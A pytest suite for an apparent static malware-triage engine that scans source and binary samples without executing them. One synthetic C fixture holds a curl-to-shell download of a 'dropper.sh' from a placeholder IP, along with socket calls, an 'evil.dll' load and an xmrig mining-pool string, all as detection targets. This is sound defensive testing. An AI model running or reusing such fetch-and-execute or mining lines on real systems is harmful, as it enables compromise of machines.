"""K4: bounded static triage, C/C++ source path and status/judgment separation."""
import ast
import hashlib
from pathlib import Path

import pytest
from sqlalchemy import delete, select

from app.core.config import settings
from app.models.models import AnalysisJob
from app.services import static_triage
from app.services.file_analysis import analyze_sample, run_analysis_job

CALCULATOR_CPP = r"""
#include <iostream>
#include <string>

class Calculator {
public:
    double add(double a, double b) { return a + b; }
    double sub(double a, double b) { return a - b; }
    double mul(double a, double b) { return a * b; }
    double div(double a, double b) {
        if (b == 0) {
            std::cerr << "division by zero" << std::endl;
            return 0;
        }
        return a / b;
    }
};

int main() {
    Calculator calc;
    double left = 0, right = 0;
    char op = '+';
    std::cout << "Calculator: ";
    std::cin >> left >> op >> right;
    switch (op) {
        case '+': std::cout << calc.add(left, right); break;
        case '-': std::cout << calc.sub(left, right); break;
        case '*': std::cout << calc.mul(left, right); break;
        case '/': std::cout << calc.div(left, right); break;
        default: std::cout << "unknown operator";
    }
    return 0;
}
"""


def test_benign_cpp_calculator_is_complete_with_explicit_coverage(tmp_path):
    path = tmp_path / "calculator.cpp"
    path.write_bytes(CALCULATOR_CPP.encode("utf-8"))

    report = analyze_sample(str(path), "calculator.cpp")
    triage = report["static_triage"]

    assert triage["file_type"] == "source_cpp"
    assert triage["status"] == "complete"
    assert report["analysis_status"] == "complete"
    assert report["file_type"] == "source_cpp"
    assert triage["verdict"] == "no_indicators_in_declared_checks"
    assert triage["verdict"] not in ("clean", "unknown")
    assert report["verdict"] == triage["verdict"]
    assert "not a benign verdict" in triage["verdict_reason"]
    assert triage["confidence"] == "medium"
    assert triage["confidence_reason"]
    assert triage["findings"] == []
    assert triage["network_literals"] == {"urls": [], "domains": [], "ips": []}
    # C++ member access (calc.add) must not be reported as an IOC domain.
    assert "calc.add" not in report["iocs"]["domains"]
    assert report["iocs"]["domains"] == []
    assert "do not treat as benign" in triage["next_step"]
    assert "no further action required" not in triage["next_step"]

    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["format_detection"] == "ran"
    assert checks["c_structure_scan"] == "ran"
    assert checks["risky_api_scan"] == "ran"
    assert checks["string_literal_scan"] == "ran"
    assert checks["preprocessor_expansion"] == "skipped"
    assert checks["compilation"] == "skipped"
    assert checks["execution"] == "skipped"
    assert triage["coverage"]["formats"] == ["source_cpp"]
    assert triage["coverage"]["limits"]["max_source_bytes"] == static_triage.SOURCE_MAX_BYTES

    functions = {entry["name"]: entry["line"] for entry in triage["structure"]["functions"]}
    assert {"add", "sub", "mul", "div", "main"} <= set(functions)
    assert functions["main"] > 15
    assert [entry["name"] for entry in triage["structure"]["classes"]] == ["Calculator"]
    classes = triage["structure"]["classes"][0]
    assert classes["line"] == 5
    assert "iostream" in triage["structure"]["includes"]
    assert "string" in triage["structure"]["includes"]
    assert triage["structure"]["line_count"] > 20
    assert triage["structure"]["truncated"] is False
    assert triage["structure"]["malformed"] == []

    assert triage["tool"]["name"] == "kraken-static"
    assert triage["tool"]["version"] == settings.APP_VERSION
    assert triage["unknowns"]
    assert report["executed_in_web_process"] is False
    assert "static-only" in report["provenance"]
    assert report["sha256"] == hashlib.sha256(CALCULATOR_CPP.encode()).hexdigest()


def test_text_without_indicators_warns_not_to_treat_as_benign(tmp_path):
    path = tmp_path / "note.txt"
    path.write_text("hello world", encoding="utf-8")
    triage = analyze_sample(str(path), "note.txt")["static_triage"]
    assert triage["verdict"] == "no_indicators_in_declared_checks"
    assert "not a benign verdict" in triage["verdict_reason"]
    assert "do not treat as benign" in triage["next_step"]


def test_malformed_source_is_partial_and_inconclusive(tmp_path):
    path = tmp_path / "broken.cpp"
    path.write_text("int main() {\n  if (x) {\n    return 1;\n", encoding="utf-8")

    report = analyze_sample(str(path), "broken.cpp")
    triage = report["static_triage"]

    assert triage["status"] == "partial"
    assert report["analysis_status"] == "partial"
    assert report["executed_in_web_process"] is False
    assert triage["verdict"] == "inconclusive"
    assert "unbalanced braces" in triage["verdict_reason"]
    assert triage["confidence"] == "low"
    assert "do not treat as benign" in triage["next_step"]
    assert triage["structure"]["truncated"] is False
    assert any("unbalanced braces" in item for item in triage["structure"]["malformed"])
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["syntax_consistency"] == "limit"

    comment = tmp_path / "comment.c"
    comment.write_text("/* never closed\nint main() { return 0; }\n", encoding="utf-8")
    triage = analyze_sample(str(comment), "comment.c")["static_triage"]
    assert triage["status"] == "partial"
    assert any("unterminated block comment" in item for item in triage["structure"]["malformed"])


def test_synthetic_indicators_report_lines_severity_and_provenance(tmp_path):
    source = (
        "#include <cstdlib>\n"
        "#include <sys/socket.h>\n"
        "int main() {\n"
        "    char buf[64];\n"
        "    strcpy(buf, \"AAAA\");\n"
        "    system(\"curl http://198.51.100.23/dropper.sh | sh\");\n"
        "    int s = socket(AF_INET, SOCK_STREAM, 0);\n"
        "    connect(s, 0, 0);\n"
        "    LoadLibraryA(\"evil.dll\");\n"
        "    const char *marker = \"stratum+tcp://pool.example.com:3333 xmrig\";\n"
        "    return 0;\n"
        "}\n"
    )
    path = tmp_path / "synthetic.c"
    path.write_text(source, encoding="utf-8")

    report = analyze_sample(str(path), "synthetic.c")
    triage = report["static_triage"]

    assert triage["file_type"] == "source_c"
    assert triage["status"] == "complete"
    assert triage["verdict"] == "indicators_observed"
    assert report["verdict"] == "indicators_observed"
    assert report["executed_in_web_process"] is False
    assert triage["confidence"] == "medium"

    findings = triage["findings"]
    by_rule = {}
    for item in findings:
        by_rule.setdefault(item["rule"], []).append(item)
    assert set(by_rule) >= {
        "command_exec", "unsafe_string_api", "network_api",
        "dynamic_loading", "suspicious_literal",
    }
    command = by_rule["command_exec"][0]
    assert command["line"] == 6
    assert command["offset"] >= 0
    assert command["severity"] == "high"
    assert command["category"] == "execution"
    assert "system(" in command["evidence"]
    assert command["source"] == "code"
    assert by_rule["unsafe_string_api"][0]["line"] == 5
    assert by_rule["unsafe_string_api"][0]["severity"] == "low"
    assert [item["line"] for item in by_rule["network_api"]] == [7, 8]
    assert by_rule["dynamic_loading"][0]["line"] == 9
    literal = by_rule["suspicious_literal"][0]
    assert literal["line"] == 10
    assert literal["source"] == "string_literal"
    assert literal["severity"] == "high"

    literals = triage["network_literals"]
    assert any("http://198.51.100.23/dropper.sh" in url for url in literals["urls"])
    assert "198.51.100.23" in literals["ips"]
    assert "pool.example.com" in literals["domains"]
    assert all(len(item["evidence"]) <= static_triage.EVIDENCE_MAX_CHARS for item in findings)


def test_oversized_and_long_source_are_partial(tmp_path, monkeypatch):
    monkeypatch.setattr(static_triage, "SOURCE_MAX_BYTES", 512)
    oversized = tmp_path / "big.cpp"
    oversized.write_text("int main() {\n" + "// filler line\n" * 200 + "}\n", encoding="utf-8")
    triage = analyze_sample(str(oversized), "big.cpp")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["structure"]["truncated"] is True
    assert "truncated" in triage["verdict_reason"]
    assert triage["verdict"] in ("inconclusive", "indicators_observed")
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["c_structure_scan"] == "limit"

    monkeypatch.setattr(static_triage, "SOURCE_MAX_BYTES", 2 * 1024 * 1024)
    monkeypatch.setattr(static_triage, "SOURCE_MAX_LINES", 50)
    long_source = tmp_path / "long.c"
    long_source.write_text("int x = 1;\n" * 200, encoding="utf-8")
    triage = analyze_sample(str(long_source), "long.c")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["structure"]["truncated"] is True
    assert triage["structure"]["line_count"] == 200
    assert triage["verdict"] == "inconclusive"
    assert "50 lines" in triage["verdict_reason"]


def test_empty_binary_and_pe_never_claim_clean(tmp_path):
    empty = tmp_path / "empty.bin"
    empty.write_bytes(b"")
    report = analyze_sample(str(empty), "empty.bin")
    assert report["file_type"] == "empty"
    assert report["analysis_status"] == "unsupported"
    assert report["verdict"] == "inconclusive"
    assert "empty file" in report["verdict_reason"]
    assert any("static triage unsupported" in item for item in report["limitations"])

    blob = tmp_path / "blob.bin"
    blob.write_bytes(b"\x00\x01\x02\x03\xff\xfe" * 100)
    report = analyze_sample(str(blob), "blob.bin")
    assert report["file_type"] == "binary"
    assert report["analysis_status"] == "partial"
    assert report["verdict"] == "inconclusive"
    assert report["verdict"] not in ("clean", "unknown")
    assert any("static triage partial" in item for item in report["limitations"])
    checks = {c["name"]: c["status"] for c in report["static_triage"]["coverage"]["checks"]}
    assert checks["format_parser"] == "skipped"
    assert checks["execution"] == "skipped"

    pe = tmp_path / "sample.exe"
    pe.write_bytes(b"MZ" + b"\x00" * 64 + b"http://198.51.100.9/x")
    report = analyze_sample(str(pe), "sample.exe")
    assert report["file_type"] == "pe"
    assert report["static_triage"]["status"] == "partial"
    # IOC strings are real observed indicators; no clean claim either way.
    assert report["verdict"] in ("indicators_observed", "inconclusive")


def test_empty_source_extension_is_unsupported_not_partial(tmp_path):
    path = tmp_path / "empty.cpp"
    path.write_bytes(b"")
    report = analyze_sample(str(path), "empty.cpp")
    assert report["file_type"] == "empty"
    assert report["analysis_status"] == "unsupported"
    assert report["verdict"] == "inconclusive"
    assert report["verdict"] not in ("clean", "unknown")


def test_static_capability_summary_matches_declared_coverage():
    summary = static_triage.capability_summary()
    assert summary["complete"] == [
        "text", "source_c", "source_c_header", "source_cpp", "source_cpp_header",
        "source_python", "source_javascript", "source_typescript", "source_shell",
        "source_powershell", "source_html", "source_json", "source_yaml", "source_xml",
        "source_css", "source_sql", "source_batch", "source_config",
        "pe", "elf", "macho", "pdf", "ole", "zip", "tar", "gzip", "bzip2", "xz",
    ]
    assert {".c", ".h", ".cpp", ".cc", ".cxx", ".hpp", ".hh"} <= set(summary["source_extensions"])
    assert {".py", ".js", ".ts", ".sh", ".ps1", ".html"} <= set(summary["source_extensions"])
    assert summary["partial_strings_only"] == ["7z", "binary", "rar"]
    assert summary["unsupported"] == ["empty"]
    formats = {row["format"]: row for row in summary["formats"]}
    assert formats["pe"]["status"] == "supported"
    assert formats["elf"]["status"] == "supported"
    assert formats["macho"]["status"] == "supported"
    assert formats["pdf"]["status"] == "supported"
    assert formats["ole"]["status"] == "supported"
    assert formats["ooxml (docx/xlsx/pptx)"]["status"] == "supported"
    assert formats["empty"]["status"] == "unsupported"
    assert any("pe_import_scan" in row["checks"] for row in summary["formats"])
    assert summary["risk_methodology"]["id"] == "kraken-static-evidence-v2"
    assert summary["risk_methodology"]["experimental"] is True
    assert summary["risk_methodology"]["labeled_corpus"] is False
    assert "min(100" in summary["risk_methodology"]["formula"]
    assert summary["formats"][0]["limits"] and summary["formats"][0]["tests"]
    assert summary["limits"]["max_archive_entries"] == static_triage.ARCHIVE_MAX_ENTRIES
    assert summary["limits"]["max_archive_depth"] == static_triage.ARCHIVE_MAX_DEPTH
    assert "compilation" in summary["skipped"]
    assert "execution" in summary["skipped"]
    assert summary["limits"]["max_source_bytes"] == static_triage.SOURCE_MAX_BYTES
    assert summary["limits"]["max_source_seconds"] == static_triage.SOURCE_MAX_SECONDS
    assert summary["engine"] == {
        "name": "kraken-static",
        "version": static_triage.ENGINE_VERSION,
    }
    assert summary["statuses"] == ["complete", "partial", "unsupported", "error"]
    assert summary["judgments"] == [
        "indicators_observed",
        "no_indicators_in_declared_checks",
        "inconclusive",
    ]


def test_text_file_status_is_complete_and_indicators_are_explicit(tmp_path):
    path = tmp_path / "notes.txt"
    path.write_text("contact c2.example.com or 203.0.113.9\n", encoding="utf-8")
    report = analyze_sample(str(path), "notes.txt")
    assert report["file_type"] == "text"
    assert report["analysis_status"] == "complete"
    assert report["verdict"] == "indicators_observed"
    assert "203.0.113.9" in report["iocs"]["ips"]

    clean = tmp_path / "plain.txt"
    clean.write_text("just a normal note\n", encoding="utf-8")
    report = analyze_sample(str(clean), "plain.txt")
    assert report["analysis_status"] == "complete"
    assert report["verdict"] == "no_indicators_in_declared_checks"
    assert report["verdict"] not in ("clean", "benign")


def test_triage_never_executes_or_compiles_and_has_no_process_imports(tmp_path):
    marker = tmp_path / "pwned.txt"
    source = (
        "#include <cstdlib>\n"
        f'int main() {{ system("echo pwned > {marker.as_posix()}"); return 0; }}\n'
    )
    path = tmp_path / "evil.cpp"
    path.write_text(source, encoding="utf-8")
    report = analyze_sample(str(path), "evil.cpp")
    assert report["verdict"] == "indicators_observed"
    assert not marker.exists()

    from app.services import static_formats_extra

    allowed = {
        "__future__", "re", "bisect", "typing", "hashlib", "time",
        "bz2", "io", "json", "lzma", "math", "struct", "tarfile", "zipfile", "zlib",
        "app", "yaml", "xml", "defusedxml", "configparser", "olefile", "rarfile",
        "pypdf", "importlib",
    }
    for module_path in (static_triage.__file__, static_formats_extra.__file__):
        tree = ast.parse(Path(module_path).read_text(encoding="utf-8"))
        imported = {
            alias.name.split(".")[0]
            for node in ast.walk(tree)
            if isinstance(node, ast.Import)
            for alias in node.names
        }
        imported |= {
            node.module.split(".")[0]
            for node in ast.walk(tree)
            if isinstance(node, ast.ImportFrom) and node.module
        }
        assert imported <= allowed, (module_path, sorted(imported - allowed))
        for banned in ("subprocess", "os", "shutil", "ctypes", "tempfile", "socket"):
            assert banned not in imported


@pytest.mark.asyncio
async def test_cpp_source_job_report_keeps_status_and_judgment(
    tmp_path, monkeypatch, test_session_factory
):
    monkeypatch.setattr(settings, "FILE_ANALYSIS_STORAGE_DIR", str(tmp_path))
    sample = tmp_path / "calculator.cpp"
    sample.write_bytes(CALCULATOR_CPP.encode("utf-8"))
    job_id = "k4-cpp-calculator"
    async with test_session_factory() as db:
        await db.execute(delete(AnalysisJob).where(AnalysisJob.job_id == job_id))
        db.add(AnalysisJob(
            job_id=job_id, sha256=hashlib.sha256(sample.read_bytes()).hexdigest(),
            filename="calculator.cpp", size=sample.stat().st_size,
            storage_path=str(sample), status="queued",
            report={"requested_engines": ["kraken"]},
        ))
        await db.commit()

    assert await run_analysis_job(job_id, test_session_factory) is True
    async with test_session_factory() as db:
        row = (await db.execute(
            select(AnalysisJob).where(AnalysisJob.job_id == job_id)
        )).scalars().first()
        assert row.status == "completed"
        report = row.report
        assert report["requested_engines"] == ["kraken"]
        assert report["sha256"] == hashlib.sha256(sample.read_bytes()).hexdigest()
        assert report["analysis_status"] == "complete"
        assert report["static_triage"]["status"] == "complete"
        assert report["static_triage"]["verdict"] == "no_indicators_in_declared_checks"
        assert report["verdict"] == "no_indicators_in_declared_checks"
        assert report["static_triage"]["file_type"] == "source_cpp"
        assert report["detonation"]["status"] in ("disabled", "not_requested")
        await db.delete(row)
        await db.commit()


def test_calculator_report_exposes_engine_hash_limits_and_summary(tmp_path):
    path = tmp_path / "calculator.cpp"
    data = CALCULATOR_CPP.encode("utf-8")
    path.write_bytes(data)

    report = analyze_sample(str(path), "calculator.cpp")
    triage = report["static_triage"]
    expected_sha = hashlib.sha256(data).hexdigest()

    assert report["sha256"] == expected_sha
    assert triage["sha256"] == expected_sha
    assert report["size"] == len(data)
    assert triage["size"] == len(data)
    assert triage["tool"]["version"] == settings.APP_VERSION
    assert triage["engine"] == {
        "name": "kraken-static",
        "version": static_triage.ENGINE_VERSION,
    }
    assert report["engine"] == triage["engine"]
    assert triage["status"] == "complete"
    assert triage["error"] is None
    limits = triage["coverage"]["limits"]
    assert limits["max_source_seconds"] == static_triage.SOURCE_MAX_SECONDS
    assert limits["max_string_literals_scanned"] == static_triage.MAX_LITERALS_SCANNED
    summary = triage["summary"]
    assert "format_detection" in summary["checks_run"]
    assert "risky_api_scan" in summary["checks_run"]
    assert "preprocessor_expansion" in summary["checks_skipped"]
    assert "execution" in summary["checks_skipped"]
    assert summary["findings_count"] == 0
    assert summary["not_an_antivirus_verdict"] is True
    assert "not an antivirus verdict" in summary["statement"].lower()
    assert "not a benign verdict" in triage["verdict_reason"]
    assert triage["provenance"]["engine"] == triage["engine"]
    assert triage["provenance"]["method"] == "bounded_lexical_scan"
    assert triage["provenance"]["observed"]
    assert triage["provenance"]["inferred"]
    assert report["analysis_status"] == "complete"


def test_minimal_c_h_hpp_sources_are_complete_without_indicators(tmp_path):
    fixtures = {
        "minimal.c": ("int main(void) { return 0; }\n", "source_c"),
        "minimal.h": (
            "#ifndef MINIMAL_H\n#define MINIMAL_H\nint add(int a, int b);\n#endif\n",
            "source_c_header",
        ),
        "minimal.hpp": (
            "struct Point { int x; int y; };\n",
            "source_cpp_header",
        ),
    }
    for name, (source, expected_type) in fixtures.items():
        path = tmp_path / name
        path.write_text(source, encoding="utf-8")
        report = analyze_sample(str(path), name)
        triage = report["static_triage"]
        assert triage["file_type"] == expected_type
        assert triage["status"] == "complete"
        assert triage["verdict"] == "no_indicators_in_declared_checks"
        assert triage["findings"] == []
        assert triage["structure"]["malformed"] == []
        assert triage["error"] is None


def test_raw_strings_comments_and_multiline_literals_are_masked_with_offsets(tmp_path):
    source = (
        "#include <string>\n"
        "// system(\"fake\"); {\n"
        "/* socket(connect( */\n"
        "static const char *doc = R\"DOC(\n"
        "system(\"not code\");\n"
        "strcpy(buf, \"x\");\n"
        "}{\n"
        ")DOC\";\n"
        "std::string q = \"balanced { brac\"\n"
        "    \"es and // comment\";\n"
        "int main() {\n"
        "    return 0;\n"
        "}\n"
    )
    path = tmp_path / "raw.cpp"
    path.write_text(source, encoding="utf-8")
    report = analyze_sample(str(path), "raw.cpp")
    triage = report["static_triage"]

    assert triage["status"] == "complete"
    assert triage["verdict"] == "no_indicators_in_declared_checks"
    assert triage["findings"] == []
    assert triage["structure"]["malformed"] == []
    assert triage["structure"]["includes"] == ["string"]
    functions = {entry["name"]: entry for entry in triage["structure"]["functions"]}
    assert "main" in functions

    real = (
        "int main() {\n"
        "  const char *raw = R\"X(system(\"not code\"))X\";\n"
        "  system(\"true positive\");\n"
        "}\n"
    )
    real_path = tmp_path / "real.cpp"
    real_path.write_text(real, encoding="utf-8")
    triage = analyze_sample(str(real_path), "real.cpp")["static_triage"]
    assert [item["rule"] for item in triage["findings"]] == ["command_exec"]
    finding = triage["findings"][0]
    assert finding["line"] == 3
    assert finding["column"] == 3
    assert finding["offset"] >= 0
    assert finding["end_offset"] > finding["offset"]
    assert finding["provenance"]["kind"] == "observed"
    assert finding["provenance"]["method"] == "lexical_regex"
    assert finding["provenance"]["column"] == 3


def test_unterminated_literal_nul_and_utf16_are_partial_not_no_indicators(tmp_path):
    broken = tmp_path / "unterminated.cpp"
    broken.write_text('int main() { const char *s = "unfinished;\nreturn 0; }\n', encoding="utf-8")
    triage = analyze_sample(str(broken), "unterminated.cpp")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["verdict"] == "inconclusive"
    assert any("unterminated string literal" in item for item in triage["structure"]["malformed"])
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["syntax_consistency"] == "limit"

    nul = tmp_path / "nul.c"
    nul.write_bytes(b"int main() {\x00 return 0; }\n")
    triage = analyze_sample(str(nul), "nul.c")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["verdict"] == "inconclusive"
    assert any("null bytes" in item for item in triage["structure"]["malformed"])

    utf16 = tmp_path / "utf16.cpp"
    utf16.write_bytes("int main() { return 0; }\n".encode("utf-16"))
    triage = analyze_sample(str(utf16), "utf16.cpp")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["verdict"] == "inconclusive"
    assert any("UTF-16" in item for item in triage["structure"]["malformed"])
    assert triage["verdict"] != "no_indicators_in_declared_checks"


def test_time_budget_is_declared_and_stops_as_partial(tmp_path, monkeypatch):
    source = tmp_path / "budget.cpp"
    source.write_text("int main() { system(\"id\"); return 0; }\n", encoding="utf-8")
    values = [0.0, 5.0]
    monkeypatch.setattr(
        static_triage.time, "monotonic",
        lambda: values.pop(0) if values else 10.0,
    )
    report = analyze_sample(str(source), "budget.cpp")
    triage = report["static_triage"]
    assert triage["status"] == "partial"
    assert triage["verdict"] == "inconclusive"
    assert "time budget" in triage["verdict_reason"]
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["time_budget"] == "limit"
    assert "max_source_seconds" in triage["coverage"]["limits"]


def test_unexpected_engine_error_is_structured_and_never_no_indicators(tmp_path, monkeypatch):
    source = tmp_path / "error.cpp"
    source.write_text("int main() { return 0; }\n", encoding="utf-8")

    def explode(*args, **kwargs):
        raise RuntimeError("parser exploded")

    monkeypatch.setattr(static_triage, "_triage_source", explode)
    report = analyze_sample(str(source), "error.cpp")
    triage = report["static_triage"]

    assert report["analysis_status"] == "error"
    assert report["verdict"] == "inconclusive"
    assert report["verdict"] != "no_indicators_in_declared_checks"
    assert "parser exploded" in report["error"]
    assert triage["status"] == "error"
    assert triage["verdict"] == "inconclusive"
    assert triage["error"] == "RuntimeError: parser exploded"
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["static_engine"] == "limit"
    assert "not treat as benign" in triage["next_step"]
    assert report["sha256"] == hashlib.sha256(source.read_bytes()).hexdigest()


@pytest.mark.asyncio
async def test_engine_error_job_is_failed_with_structured_report_preserved(
    tmp_path, monkeypatch, test_session_factory
):
    monkeypatch.setattr(settings, "FILE_ANALYSIS_STORAGE_DIR", str(tmp_path))
    source = tmp_path / "error-job.cpp"
    source.write_text("int main() { return 0; }\n", encoding="utf-8")
    job_id = "k4-error-job"
    async with test_session_factory() as db:
        await db.execute(delete(AnalysisJob).where(AnalysisJob.job_id == job_id))
        db.add(AnalysisJob(
            job_id=job_id, sha256=hashlib.sha256(source.read_bytes()).hexdigest(),
            filename="error-job.cpp", size=source.stat().st_size,
            storage_path=str(source), status="queued",
            report={"requested_engines": ["kraken"]},
        ))
        await db.commit()

    def explode(*args, **kwargs):
        raise RuntimeError("parser exploded")

    monkeypatch.setattr(static_triage, "_triage_source", explode)
    assert await run_analysis_job(job_id, test_session_factory) is True
    async with test_session_factory() as db:
        row = (await db.execute(
            select(AnalysisJob).where(AnalysisJob.job_id == job_id)
        )).scalars().first()
        assert row.status == "failed"
        assert "parser exploded" in row.error
        assert row.report["analysis_status"] == "error"
        assert row.report["verdict"] == "inconclusive"
        assert row.report["requested_engines"] == ["kraken"]
        assert row.report["static_triage"]["status"] == "error"
        assert row.report["verdict"] != "no_indicators_in_declared_checks"
        assert row.report["detonation"]["status"] == "not_run"


def test_full_sample_sha256_when_static_prefix_is_bounded(tmp_path, monkeypatch):
    payload = (
        b"int main() { system(\"id\"); return 0; }\n"
        + b"// filler line\n" * 100
    )
    path = tmp_path / "large.cpp"
    path.write_bytes(payload)
    monkeypatch.setattr(settings, "FILE_ANALYSIS_MAX_BYTES", 96)
    monkeypatch.setattr(static_triage, "SOURCE_MAX_BYTES", 64)

    report = analyze_sample(str(path), "large.cpp")
    triage = report["static_triage"]
    expected_sha = hashlib.sha256(payload).hexdigest()
    assert report["sha256"] == expected_sha
    assert report["size"] == len(payload)
    assert triage["sha256"] == expected_sha
    assert triage["size"] == len(payload)
    assert triage["status"] == "partial"
    assert triage["structure"]["truncated"] is True
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["c_structure_scan"] == "limit"
    assert triage["coverage"]["limits"]["max_source_bytes"] == 64


def test_network_literal_references_keep_line_and_column_provenance(tmp_path):
    source = (
        "#include <cstdlib>\n"
        "int main() {\n"
        "    const char *url = \"https://c2.example.net/a\";\n"
        "    const char *ip = \"203.0.113.77\";\n"
        "    system(\"id\");\n"
        "    return 0;\n"
        "}\n"
    )
    path = tmp_path / "refs.c"
    path.write_bytes(source.encode("utf-8"))
    triage = analyze_sample(str(path), "refs.c")["static_triage"]

    assert triage["status"] == "complete"
    assert triage["verdict"] == "indicators_observed"
    assert "c2.example.net" in triage["network_literals"]["domains"]
    assert "203.0.113.77" in triage["network_literals"]["ips"]
    assert "https://c2.example.net/a" in triage["network_literals"]["urls"]
    refs = triage["network_literal_references"]
    url_ref = next(item for item in refs if item["type"] == "url")
    assert url_ref["line"] == 3
    assert url_ref["column"] > 0
    assert url_ref["offset"] == source.index("https://c2.example.net/a")
    assert url_ref["provenance"] == "string_literal"
    ip_ref = next(item for item in refs if item["type"] == "ip")
    assert ip_ref["line"] == 4
    command = next(item for item in triage["findings"] if item["rule"] == "command_exec")
    assert command["line"] == 5
    assert command["column"] == 5
    assert command["provenance"]["line"] == 5


def test_analysis_ui_renders_triage_fields():
    js_path = Path(__file__).resolve().parents[2] / "app" / "static" / "js" / "analysis.js"
    js = js_path.read_text(encoding="utf-8")
    assert "function renderStaticTriage" in js
    assert "function triageStatusBadge" in js
    for needle in ("static_triage", "analysis_status", "verdict_reason", "next_step", "Coverage and checks", "Static findings"):
        assert needle in js
    assert "renderStaticTriage(report)" in js
